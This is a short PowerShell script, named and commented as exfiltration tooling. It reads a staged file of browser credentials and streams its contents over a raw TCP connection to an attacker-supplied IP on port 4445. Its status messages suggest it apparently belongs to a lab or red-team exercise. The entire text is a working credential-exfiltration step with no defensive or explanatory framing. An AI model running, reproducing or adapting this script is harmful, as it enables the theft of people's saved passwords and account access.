# exfil_browser_creds.ps1 - streams the staged credential DB over TCP to the attacker.
param([string]$AttackerIP)
$ErrorActionPreference = "Stop"
$file = "C:\browser\browser_credentials.txt"
if (-not (Test-Path $file)) { throw "EXFIL-RUN: missing $file" }
$data = [System.IO.File]::ReadAllText($file)
$client = New-Object System.Net.Sockets.TcpClient
try {
    $client.Connect($AttackerIP, 4445)
    $stream = $client.GetStream()
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($data)
    $stream.Write($bytes, 0, $bytes.Length)
    Write-Host "EXFIL-RUN: done. sent $($bytes.Length) bytes -> $AttackerIP:4445"
} finally {
    $client.Close()
}
